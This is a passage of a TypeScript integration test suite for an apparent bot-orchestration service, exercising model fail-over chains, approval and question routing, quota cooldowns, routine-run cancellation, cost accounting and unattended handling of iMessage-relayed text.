    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    const transcript = async (): Promise<any[]> =>
      (await api("GET", "/api/bots")).body.bots.find((candidate: { id: string }) => candidate.id === bot.id)?.messages ?? [];
    const chips = async (prefix: string): Promise<string[]> =>
      (await transcript())
        .flatMap((message) => (message?.tool?.name ? [String(message.tool.name)] : []))
        .filter((name) => name.startsWith(prefix));
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: claude.models.default,
          fallbacks: [
            { instanceId: "rejector", model: rejected },
            { instanceId: "claude", model: claude.models.default },
          ],
        },
      })).status).toBe(200);

      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail, get rejected, then hang" })).status).toBe(202);
      // the walk reaches the healthy entry behind the rejected one
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.activeModelSelection?.instanceId;
      }, { timeout: 30_000 }).toBe("claude");

      const rows = await transcript();
      expect(await chips(`Fell over to ${rejected}`)).toHaveLength(1);
      expect(await chips(`Fell over to ${claude.models.default}`)).toHaveLength(1);
      // the rejection is an error row the person can read, never bot text
      expect(await chips(`error: Claude can't use the model ${rejected}`)).toHaveLength(1);
      expect(rows.some((message) => message.kind === "text" && /issue with the selected model/i.test(message.text ?? ""))).toBe(false);

      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.busy;
      }, { timeout: 20_000 }).toBe(false);

      // A fresh turn starts at the primary again, fails the same way, and this
      // time walks straight past the entry the provider already rejected.
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "again" })).status).toBe(202);
      await expect.poll(async () => (await chips(`Fell over to ${claude.models.default}`)).length, { timeout: 30_000 }).toBe(2);
      expect(await chips(`Fell over to ${rejected}`)).toHaveLength(1);
      expect(await chips(`error: Claude can't use the model ${rejected}`)).toHaveLength(1);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 120_000);

  it("a fail-over that cannot start says so and keeps walking the chain", async () => {
    // The fallback's startTurn throws before dispatch when its instance is
    // gone.  No turn.completed follows, so the walk used to stop in silence on
    // a "Fell over to" notice with only a console.error behind it.
    const claude = (await api("GET", "/api/instances")).body.instances.find(
      (instance: { instanceId: string }) => instance.instanceId === "claude",
    );
    const bot = (await api("POST", "/api/bots")).body.bot;
    const names = async (): Promise<string[]> =>
      ((await api("GET", "/api/bots")).body.bots.find((candidate: { id: string }) => candidate.id === bot.id)?.messages ?? [])
        .flatMap((message: any) => (message?.tool?.name ? [String(message.tool.name)] : []));
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: claude.models.default,
          fallbacks: [
            { instanceId: "retired-engine", model: "retired-model" },
            { instanceId: "claude", model: claude.models.default },
          ],
        },
      })).status).toBe(200);

      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail, skip the retired engine, then hang" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return state?.activeModelSelection?.instanceId;
      }, { timeout: 30_000 }).toBe("claude");

      const all = await names();
      expect(all.some((name) => /^Couldn't start retired-model .* "retired-engine" is unavailable/.test(name))).toBe(true);
      expect(all.some((name) => name === "Fell over to retired-model")).toBe(true);
      expect(all.some((name) => name === `Fell over to ${claude.models.default}`)).toBe(true);
      const current = (await api("GET", "/api/bots")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      const refused = current.messages.find((message: { tool?: { name?: string } }) =>
        message.tool?.name === "Fell over to retired-model",
      );
      expect(refused.tool).toMatchObject({ ok: false, detail: expect.stringContaining("Execution host: unknown") });
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 120_000);

  it("delivers a room approval to the fallback instance that opened it", async () => {
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude2 = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude2");
    const bot = (await api("POST", "/api/bots")).body.bot;
    const room = (await api("POST", "/api/groups", {
      name: "Fallback approval owner",
      memberIds: [bot.id],
    })).body.group;
    let socket: Socket | undefined;
    try {
      expect((await api("PATCH", `/api/groups/${room.id}/setup`, { action: "skip" })).status).toBe(200);
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: claude2.models.default,
          fallbacks: [{ instanceId: "claude2", model: claude2.models.default }],
        },
      })).status).toBe(200);
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/groups/${room.id}/messages`, { text: "fail over, then ask" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots")).body;
        const current = state.groups.find((candidate: { id: string }) => candidate.id === room.id);
        return current?.messages.some((message: { tool?: { name?: string } }) =>
          message.tool?.name?.startsWith("Fell over to"),
        );
      }, { timeout: 20_000 }).toBe(true);

      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      const dump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        mcpConfig: { mcpServers: { botfleet: { args: string[] } } };
      };
      socket = await connectSocket(dump.mcpConfig.mcpServers.botfleet.args[1]);
      const brokerAnswer = new Promise<{ behavior: string }>((resolve) => {
        let buffer = "";
        socket!.on("data", (chunk) => {
          buffer += chunk;
          const newline = buffer.indexOf("\n");
          if (newline !== -1) resolve(JSON.parse(buffer.slice(0, newline)));
        });
      });
      socket.write(JSON.stringify({
        t: "ask",
        id: "fallback-room-approval",
        tool: "Bash",
        input: { command: "echo safe" },
      }) + "\n");
      await expect.poll(async () => {
        const transcript = await api("GET", `/api/threads/${room.threadId}/messages?limit=200`);
        return transcript.body.messages.some(
          (message: { card?: { requestId?: string } }) => message.card?.requestId === "fallback-room-approval",
        );
      }, { timeout: 5_000 }).toBe(true);

      const transcript = await api("GET", `/api/threads/${room.threadId}/messages?limit=200`);
      const approval = transcript.body.messages.find(
        (message: { card?: { requestId?: string } }) => message.card?.requestId === "fallback-room-approval",
      );
      const scopedURL = `/api/threads/${room.threadId}/respond?expectedQuestionId=${encodeURIComponent(approval.id)}`;
      expect((await api("POST", scopedURL, {
        requestId: "fallback-room-approval", behavior: "answer", message: "Blue",
      })).status).toBe(409);

      const roomGrant = await api("POST", `/api/bots/${bot.id}/always-allow`, {
        allowKey: "Bash:echo", threadId: room.threadId, requestId: "fallback-room-approval",
      });
      expect(roomGrant.status).toBe(200);
      expect(roomGrant.body.bot.alwaysAllow).toContain("Bash:echo");
      const wrongRequest = await api("POST", `/api/bots/${bot.id}/always-allow`, {
        allowKey: "Bash:echo", threadId: room.threadId, requestId: "other-request",
      });
      expect(wrongRequest.status).toBe(409);
      const answered = await api("POST", `/api/threads/${room.threadId}/respond`, {
        requestId: "fallback-room-approval",
        behavior: "allow",
      });
      expect(answered).toEqual({ status: 200, body: { ok: true, outcome: "allowed-once" } });
      await expect(brokerAnswer).resolves.toMatchObject({ behavior: "allow" });
    } finally {
      socket?.destroy();
      await api("POST", `/api/groups/${room.id}/interrupt`, { threadId: room.threadId });
      await api("DELETE", `/api/groups/${room.id}`);
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 30_000);

  it("publishes the matching transcript card ID for each open text question", async () => {
    const instances = (await api("GET", "/api/instances")).body.instances;
    const claude = instances.find((instance: { instanceId: string }) => instance.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    let stream: Awaited<ReturnType<typeof openSse>> | undefined;
    let socket: Socket | undefined;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "claude", model: claude.models.default },
        notifications: true,
        autoApprove: false,
      })).status).toBe(200);
      stream = await openSse(`${BASE}/api/events`);
      await stream.until((frame) => frame.kind === "hello");
      rmSync(fakeClaudeDump, { force: true });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "Ask two questions" })).status).toBe(202);
      await expect.poll(() => existsSync(fakeClaudeDump), { timeout: 5_000 }).toBe(true);
      const dump = JSON.parse(readFileSync(fakeClaudeDump, "utf8")) as {
        mcpConfig: { mcpServers: { botfleet: { args: string[] } } };
      };
      socket = await connectSocket(dump.mcpConfig.mcpServers.botfleet.args[1]);
      const delivered: { id: string; behavior: string; message: string }[] = [];
      createInterface({ input: socket }).on("line", (line) => delivered.push(JSON.parse(line)));
      const ask = [
        { id: "text-branch", kind: "question", tool: "ask_user", input: { question: "Which branch?", choices: ["main", "next"] } },
        { id: "text-owner", kind: "question", tool: "ask_user", input: { question: "Who should own it?" } },
        { id: "permission", tool: "Bash", input: { command: "echo safe" } },
      ];
      socket.write(ask.map((value) => JSON.stringify({ t: "ask", ...value }) + "\n").join(""));
      const cards = new Set<string>();
      for (const { id, kind } of ask) {
        const { message } = await stream.until((frame) =>
          frame.kind === "message" && frame.threadId === bot.threadId && frame.message?.card?.requestId === id);
        const { notification } = await stream.until((frame) => frame.kind === "notify" && frame.notification?.requestId === id);
        expect(notification).toMatchObject({ botId: bot.id, threadId: bot.threadId, requestId: id });
        if (kind === "question") {
          expect(notification).toMatchObject({ kind, messageId: message.id, textReply: true });
          cards.add(notification.messageId);
        } else {
          expect(notification.kind).toBe("approval");
          expect(notification).not.toHaveProperty("textReply");
        }
      }
      expect(cards.size).toBe(2);
      const [branchCard, ownerCard] = [...cards];
      const respond = (messageId: string, requestId: string, message: string) =>
        api("POST", "/api/threads/" + bot.threadId + "/respond?expectedQuestionId=" + encodeURIComponent(messageId),
          { requestId, behavior: "answer", message });
      expect((await respond(branchCard, "text-owner", "wrong answer")).status).toBe(409);
      expect((await respond(ownerCard, "text-owner", "  preserve spaces  ")).body.outcome).toBe("answered");
      expect((await respond(ownerCard, "text-owner", "duplicate")).status).toBe(409);
      expect((await respond(branchCard, "text-branch", "custom branch")).body.outcome).toBe("answered");
      const page = await api("GET", "/api/threads/" + bot.threadId + "/messages?limit=200");
      const permission = page.body.messages.find((m: { card?: { requestId?: string } }) => m.card?.requestId === "permission");
      expect(permission.card.answered).toBeUndefined();
      await expect.poll(() => delivered).toMatchObject([
        { id: "text-owner", behavior: "answer", message: "  preserve spaces  " },
        { id: "text-branch", behavior: "answer", message: "custom branch" },
      ]);
    } finally {
      stream?.close();
      socket?.destroy();
      await api("POST", `/api/bots/${bot.id}/interrupt`, {});
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  }, 30_000);

  it("records a quota cooldown against the fallback engine that actually ran", async () => {
    expect((await api("PATCH", "/api/instances/quota", { enabled: true })).status).toBe(200);
    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const crasher = instances.find((instance: { instanceId: string }) => instance.instanceId === "crasher");
    const quota = instances.find((instance: { instanceId: string }) => instance.instanceId === "quota");
    expect(crasher?.snapshot.state).toBe("available");
    expect(quota?.snapshot.state).toBe("available");

    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "crasher",
          model: crasher.models.default,
          fallbacks: [{ instanceId: "quota", model: quota.models.default }],
        },
      })).status).toBe(200);

      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "fail over into quota" })).status).toBe(202);
      await expect.poll(async () => {
        const quotas = (await api("GET", "/api/quotas")).body.cooldowns as Array<{
          botId: string;
          instanceId: string;
          model: string;
        }>;
        return quotas.find((cooldown) => cooldown.botId === bot.id);
      }, { timeout: 20_000 }).toMatchObject({
        botId: bot.id,
        instanceId: "quota",
        model: quota.models.default,
      });

      const cooldowns = (await api("GET", "/api/quotas")).body.cooldowns as Array<{
        botId: string;
        instanceId: string;
      }>;
      expect(cooldowns.some((cooldown) => cooldown.botId === bot.id && cooldown.instanceId === "crasher")).toBe(false);
      const after = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      expect(after.modelSelection.instanceId).toBe("crasher");
      expect(after.busy).toBe(false);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/quota", { enabled: false })).status).toBe(200);
    }
  }, 30_000);

  it("cancels only the routine run selected by an exact current receipt", async () => {
    const botIds: string[] = [];
    const routineIds: string[] = [];
    const runIds: string[] = [];
    const listedRun = z.looseObject({
      id: z.string().min(1),
      botId: z.string().min(1),
      routineId: z.string().min(1),
      createdAt: z.number().finite(),
      scheduledFor: z.number().finite(),
      runOn: z.enum(["bot", "cloud"]),
      threadId: z.string().min(1).optional(),
      startedAt: z.number().finite().optional(),
      status: z.enum(["queued", "running", "waiting", "completed", "failed", "cancelled", "missed"]),
    });
    const getRun = async (id: string) => {
      const listed = await api("GET", "/api/routines");
      expect(listed.status).toBe(200);
      return z.array(listedRun).parse(listed.body.runs).find((run) => run.id === id);
    };
    const selectRun = (run: z.infer<typeof listedRun>) => {
      const { id, botId, routineId, createdAt, scheduledFor, runOn, status, threadId, startedAt } = run;
      return { id, botId, routineId, createdAt, scheduledFor, runOn, status, threadId, startedAt };
    };
    const runNow = async (routineId: string): Promise<string> => {
      const response = await api("POST", `/api/routines/${routineId}/run`, {});
      expect(response.status).toBe(201);
      const id: string = response.body.run.id;
      runIds.push(id);
      return id;
    };
    const isBusy = async (botId: string): Promise<boolean | undefined> => {
      const { body } = await api("GET", "/api/bots?messages=0");
      return body.bots.find((bot: { id: string }) => bot.id === botId)?.busy;
    };

    try {
      const instances = (await api("GET", "/api/instances")).body.instances;
      const fixtures: Array<{ botId: string; routineId: string; runId: string }> = [];
      for (const instanceId of ["claude", "claude2"]) {
        const instance = instances.find((candidate: { instanceId: string }) => candidate.instanceId === instanceId);
        const createdBot = await api("POST", "/api/bots");
        const botId: string = createdBot.body.bot.id;
        botIds.push(botId);
        expect((await api("PATCH", `/api/bots/${botId}`, {
          modelSelection: { instanceId, model: instance.models.default },
        })).status).toBe(200);

        const prompt = `Hold the selected-run fixture for ${botId}`;
        const createdRoutine = await api("POST", "/api/routines", {
          name: "Selected Run Fixture",
          prompt,
          botId,
          runOn: "bot",
          enabled: false,
          schedule: { type: "daily", time: "10:00", weekdays: [1] },
        });
        expect(createdRoutine.status).toBe(201);
        const routineId: string = createdRoutine.body.routine.id;
        routineIds.push(routineId);
        const runId = await runNow(routineId);
        await expect.poll(async () => getRun(runId), { timeout: winSettleMs(5_000) }).toMatchObject({
          status: "running", startedAt: expect.any(Number), threadId: expect.any(String),
        });
        // The fake CLI writes the dump after it receives the routine's prompt.
        await expect.poll(() => {
          if (!existsSync(fakeClaudeDump)) return false;
          const dump = z.object({ prompt: z.json() }).parse(JSON.parse(readFileSync(fakeClaudeDump, "utf8")));
          return JSON.stringify(dump.prompt).includes(prompt);
        }, { timeout: winSettleMs(5_000) }).toBe(true);
        fixtures.push({ botId, routineId, runId });
      }

      const [target, other] = fixtures;
      const expectedRun = selectRun((await getRun(target.runId))!);
      const otherRun = selectRun((await getRun(other.runId))!);
      const targetPath = `/api/routine-runs/${target.runId}/cancel-selected`;
      for (const malformed of [
        {},
        { expectedRun: { ...expectedRun, scheduledFor: undefined } },
        { expectedRun: { ...expectedRun, finishedAt: Date.now() } },
        { expectedRun, extra: true },
        { expectedRun: { ...expectedRun, id: otherRun.id } },
      ]) {
        expect((await api("POST", targetPath, malformed)).status).toBe(400);
      }
      for (const stale of [
        { ...expectedRun, startedAt: expectedRun.startedAt! - 1 },
        { ...expectedRun, threadId: otherRun.threadId },
        { ...expectedRun, botId: otherRun.botId },
        { ...expectedRun, routineId: otherRun.routineId },
        { ...expectedRun, createdAt: expectedRun.createdAt - 1 },
        { ...expectedRun, scheduledFor: expectedRun.scheduledFor - 1 },
      ]) {
        expect((await api("POST", targetPath, { expectedRun: stale })).status).toBe(409);
      }
      expect(await getRun(target.runId)).toMatchObject(expectedRun);
      expect(await isBusy(target.botId)).toBe(true);

      const queuedId = await runNow(target.routineId);
      const queued = selectRun((await getRun(queuedId))!);
      expect(queued.status).toBe("queued");
      const cancelledQueue = await api("POST", `/api/routine-runs/${queuedId}/cancel-selected`, { expectedRun: queued });
      expect(cancelledQueue.status).toBe(200);
      expect(cancelledQueue.body.interruption).toBe("not-needed");
      expect(cancelledQueue.body.run).toMatchObject({ id: queuedId, status: "cancelled", finishedAt: expect.any(Number) });
      expect(await getRun(target.runId)).toMatchObject(expectedRun);
      expect(await isBusy(target.botId)).toBe(true);

      const cancelledTarget = await api("POST", targetPath, { expectedRun });
      expect(cancelledTarget.status).toBe(200);
      expect(cancelledTarget.body.interruption).toBe("requested");
      expect(cancelledTarget.body.run).toMatchObject({ id: target.runId, status: "cancelled", finishedAt: expect.any(Number) });
      await expect.poll(() => isBusy(target.botId), { timeout: winSettleMs(5_000) }).toBe(false);
      expect((await api("POST", targetPath, { expectedRun })).status).toBe(409);
      expect(await getRun(target.runId)).toMatchObject(cancelledTarget.body.run);
      expect(await getRun(other.runId)).toMatchObject(otherRun);
      expect(await isBusy(other.botId)).toBe(true);
    } finally {
      for (const runId of runIds.reverse()) await api("POST", `/api/routine-runs/${runId}/cancel`);
      for (const routineId of routineIds) await api("DELETE", `/api/routines/${routineId}`);
      for (const botId of botIds) {
        await api("POST", `/api/bots/${botId}/interrupt`, {});
        await api("DELETE", `/api/bots/${botId}`);
      }
    }
  }, 45_000);

  it("keeps routine receipts queued when the primary model is cooling with no viable fallback", async () => {
    expect((await api("PATCH", "/api/instances/quota", { enabled: true })).status).toBe(200);
    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const quota = instances.find((instance: { instanceId: string }) => instance.instanceId === "quota");
    expect(quota?.snapshot.state).toBe("available");

    const bot = (await api("POST", "/api/bots")).body.bot;
    let routineId: string | undefined;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "quota",
          model: quota.models.default,
          fallbacks: [{ instanceId: "quota", model: quota.models.default }],
        },
      })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/quotaProse", { enabled: true })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "cool the primary model" })).status).toBe(202);
      await expect.poll(async () => {
        // SAFETY: The harness /api/quotas response returns cooldown rows with botId fields.
        const cooldowns = (await api("GET", "/api/quotas")).body.cooldowns as Array<{ botId: string }>;
        return cooldowns.some((cooldown) => cooldown.botId === bot.id);
      }, { timeout: 15_000 }).toBe(true);

      const created = await api("POST", "/api/routines", {
        name: "Cooldown queue probe",
        prompt: "Process the queued event",
        botId: bot.id,
        runOn: "bot",
        enabled: false,
        schedule: { type: "daily", time: "10:00", weekdays: [1] },
      });
      expect(created.status).toBe(201);
      routineId = created.body.routine.id;
      const delivered = await api("POST", `/api/routines/${routineId}/run`, {});
      expect(delivered.status).toBe(201);
      const accepted = delivered.body.run;

      await expect.poll(async () => {
        // SAFETY: /api/routines returns run rows with status and optional holdReason fields.
        const runs = (await api("GET", "/api/routines")).body.runs as Array<{
          id: string;
          status: string;
          holdReason?: string;
        }>;
        return runs.find((run) => run.id === accepted.id);
      }, { timeout: 10_000 }).toMatchObject({
        id: accepted.id,
        status: "queued",
        holdReason: expect.stringMatching(/cooling down.*start automatically/i),
      });

      const quotaProse = (await api("GET", "/api/instances?fresh=1")).body.instances.find(
        (instance: { instanceId: string }) => instance.instanceId === "quotaProse",
      );
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "quotaProse", model: quotaProse.models.default },
      })).status).toBe(200);
      await expect.poll(async () => {
        // SAFETY: /api/routines returns run rows keyed by the ingress runId.
        const runs = (await api("GET", "/api/routines")).body.runs as Array<{ id: string; status: string }>;
        return runs.find((run) => run.id === accepted.id);
      }, { timeout: 20_000 }).toMatchObject({ id: accepted.id, status: "completed" });
    } finally {
      if (routineId) await api("DELETE", `/api/routines/${routineId}`);
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/quota", { enabled: false })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/quotaProse", { enabled: false })).status).toBe(200);
    }
  }, 30_000);

  it("resumes a capacity-held routine when another bot succeeds on the same model route", async () => {
    const gate = join(home, "capacity-route-healthy");
    const cli = writeFakeClaudeWrapper(join(home, "fake-capacity-route"), "happy", {
      replyGate: {
        path: gate,
        present: "The same model route is working successfully.",
        absent: "HTTP 429: concurrency limit reached; retry after 120 seconds",
      },
    });
    expect((await api("PATCH", "/api/instances/quotaProse", { cli, enabled: true })).status).toBe(200);
    const instance = (await api("GET", "/api/instances?fresh=1")).body.instances.find(
      (candidate: { instanceId: string }) => candidate.instanceId === "quotaProse",
    );
    const first = (await api("POST", "/api/bots")).body.bot;
    const sibling = (await api("POST", "/api/bots")).body.bot;
    let routineId: string | undefined;
    try {
      for (const candidate of [first, sibling]) {
        expect((await api("PATCH", `/api/bots/${candidate.id}`, {
          modelSelection: {
            instanceId: instance.instanceId,
            model: instance.models.default,
            fallbacks: [{ instanceId: instance.instanceId, model: instance.models.default }],
          },
        })).status).toBe(200);
      }
      expect((await api("POST", `/api/bots/${first.id}/messages`, { text: "probe a busy route" })).status).toBe(202);
      await expect.poll(async () => {
        const state = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === first.id,
        );
        return state?.busy;
      }, { timeout: 15_000 }).toBe(false);
      // SAFETY: /api/quotas returns the cooldown rows in the harness response contract.
      const cooldowns = (await api("GET", "/api/quotas")).body.cooldowns as Array<{ botId: string }>;
      expect(cooldowns.some((row) => row.botId === first.id)).toBe(false);

      const created = await api("POST", "/api/routines", {
        name: "Transient capacity queue probe",
        prompt: "Process the pending capacity event",
        botId: first.id,
        runOn: "bot",
        enabled: false,
        schedule: { type: "daily", time: "10:00", weekdays: [1] },
      });
      expect(created.status).toBe(201);
      routineId = created.body.routine.id;
      const delivered = await api("POST", `/api/routines/${routineId}/run`, {});
      expect(delivered.status).toBe(201);
      const accepted = delivered.body.run;
      const receipt = async () => {
        // SAFETY: /api/routines returns run rows with these public status fields.
        const runs = (await api("GET", "/api/routines")).body.runs as Array<{ id: string; status: string; holdReason?: string }>;
        return runs.find((row) => row.id === accepted.id);
      };
      await expect.poll(receipt, { timeout: 10_000 }).toMatchObject({
        status: "queued",
        holdReason: expect.stringMatching(/temporarily at capacity/i),
      });

      writeFileSync(gate, "healthy");
      expect((await api("POST", `/api/bots/${sibling.id}/messages`, { text: "prove the same route is healthy" })).status).toBe(202);
      // The receipt resumes well before its two-minute Retry-After because
      // the other bot's live provider activity proves this exact route works.
      await expect.poll(receipt, { timeout: 20_000 }).toMatchObject({ id: accepted.id, status: "completed" });
    } finally {
      if (routineId) await api("DELETE", `/api/routines/${routineId}`);
      await api("DELETE", `/api/bots/${first.id}`);
      await api("DELETE", `/api/bots/${sibling.id}`);
      rmSync(gate, { force: true });
      expect((await api("PATCH", "/api/instances/quotaProse", { cli: fakeQuotaProseCli, enabled: false })).status).toBe(200);
    }
  }, 45_000);

  it("does not cool down or replay a successful reply that discusses subscription accounting", async () => {
    expect((await api("PATCH", "/api/instances/quotaProse", { enabled: true })).status).toBe(200);
    expect((await api("PATCH", "/api/instances/quota", { enabled: true })).status).toBe(200);
    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const quotaProse = instances.find((instance: { instanceId: string }) => instance.instanceId === "quotaProse");
    const quota = instances.find((instance: { instanceId: string }) => instance.instanceId === "quota");
    expect(quotaProse?.snapshot.state).toBe("available");
    expect(quota?.snapshot.state).toBe("available");

    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "quotaProse",
          model: quotaProse.models.default,
          fallbacks: [{ instanceId: "quota", model: quota.models.default }],
        },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "summarize the accounting work" })).status).toBe(202);
      await expect.poll(async () => {
        const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return current?.busy;
      }, { timeout: 10_000 }).toBe(false);

      const transcript = (await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`)).body.messages as Array<{
        text?: string;
        tool?: { name?: string };
      }>;
      expect(transcript.filter((message) => message.text === "The subscription accounting review is complete.")).toHaveLength(1);
      expect(transcript.some((message) => message.text?.includes("You've hit your session limit"))).toBe(false);
      expect(transcript.some((message) => message.tool?.name?.startsWith("Fell over to "))).toBe(false);
      const cooldowns = (await api("GET", "/api/quotas")).body.cooldowns as Array<{ botId: string }>;
      expect(cooldowns.some((cooldown) => cooldown.botId === bot.id)).toBe(false);
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/quotaProse", { enabled: false })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/quota", { enabled: false })).status).toBe(200);
    }
  }, 30_000);

  it("still falls over from a successful-looking standalone quota chip", async () => {
    expect((await api("PATCH", "/api/instances/quota", { enabled: true })).status).toBe(200);
    expect((await api("PATCH", "/api/instances/pricedClaude", { enabled: true })).status).toBe(200);
    const instances = (await api("GET", "/api/instances?fresh=1")).body.instances;
    const quota = instances.find((instance: { instanceId: string }) => instance.instanceId === "quota");
    const pricedClaude = instances.find((instance: { instanceId: string }) => instance.instanceId === "pricedClaude");
    expect(quota?.snapshot.state).toBe("available");
    expect(pricedClaude?.snapshot.state).toBe("available");

    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: {
          instanceId: "quota",
          model: quota.models.default,
          fallbacks: [{ instanceId: "pricedClaude", model: pricedClaude.models.default }],
        },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "exercise the terminal quota chip" })).status).toBe(202);
      await expect.poll(async () => {
        const transcript = (await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`)).body.messages as Array<{
          text?: string;
        }>;
        return transcript.some((message) => message.text === "hello from fake claude");
      }, { timeout: 15_000 }).toBe(true);

      const transcript = (await api("GET", `/api/threads/${bot.threadId}/messages?limit=200`)).body.messages as Array<{
        text?: string;
        tool?: { name?: string };
      }>;
      expect(transcript.some((message) => message.text?.includes("You've hit your session limit"))).toBe(true);
      expect(transcript.some((message) => message.tool?.name?.startsWith("Fell over to "))).toBe(true);
      const cooldowns = (await api("GET", "/api/quotas")).body.cooldowns as Array<{
        botId: string;
        instanceId: string;
        error: string;
      }>;
      expect(cooldowns).toContainEqual(expect.objectContaining({
        botId: bot.id,
        instanceId: "quota",
        error: "You've hit your session limit · resets in 30 minutes",
      }));
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/quota", { enabled: false })).status).toBe(200);
      expect((await api("PATCH", "/api/instances/pricedClaude", { enabled: false })).status).toBe(200);
    }
  }, 30_000);

  it("keeps Claude subscription-equivalent prices out of the task's actual-spend total", async () => {
    expect((await api("PATCH", "/api/instances/pricedClaude", { enabled: true })).status).toBe(200);
    const pricedClaude = (await api("GET", "/api/instances?fresh=1")).body.instances.find(
      (instance: { instanceId: string }) => instance.instanceId === "pricedClaude",
    );
    expect(pricedClaude?.snapshot.state).toBe("available");
    const bot = (await api("POST", "/api/bots")).body.bot;

    try {
      expect((await api("PATCH", `/api/bots/${bot.id}`, {
        modelSelection: { instanceId: "pricedClaude", model: pricedClaude.models.default },
      })).status).toBe(200);
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "report subscription usage" })).status).toBe(202);

      await expect.poll(async () => {
        const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
          (candidate: { id: string }) => candidate.id === bot.id,
        );
        return current?.busy;
      }, { timeout: 20_000 }).toBe(false);
      const current = (await api("GET", "/api/bots?messages=0")).body.bots.find(
        (candidate: { id: string }) => candidate.id === bot.id,
      );
      const task = current.tasks.find((candidate: { threadId: string }) => candidate.threadId === bot.threadId);
      expect(task.usage).toMatchObject({ input: 12, output: 5, costUsd: null, turns: 1 });
    } finally {
      await api("DELETE", `/api/bots/${bot.id}`);
      expect((await api("PATCH", "/api/instances/pricedClaude", { enabled: false })).status).toBe(200);
    }
  }, 30_000);

  it("runs iMessage-relayed text as an unattended imessage turn, not an attended one", async () => {
    // S8: text from an outside iMessage sender must never get attended
    // semantics (Auto mode / Always-allow) just because it arrived over the
    // owner-linked relay.
    const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    const transcript = async () => (await api("GET", `/api/threads/${bot.threadId}/messages?limit=50`)).body.messages as Array<{
      role: string; text?: string; automationSource?: string;
    }>;
    try {
      await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "[from iMessage] hello from outside", source: "imessage" })).status).toBe(202);
      await expect.poll(async () => (await transcript()).find((message) => message.text?.includes("hello from outside"))?.automationSource, { timeout: 10_000 }).toBe("imessage");
      const inbound = (await transcript()).find((message) => message.text?.includes("hello from outside"));
      expect(inbound?.role).toBe("system");

      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
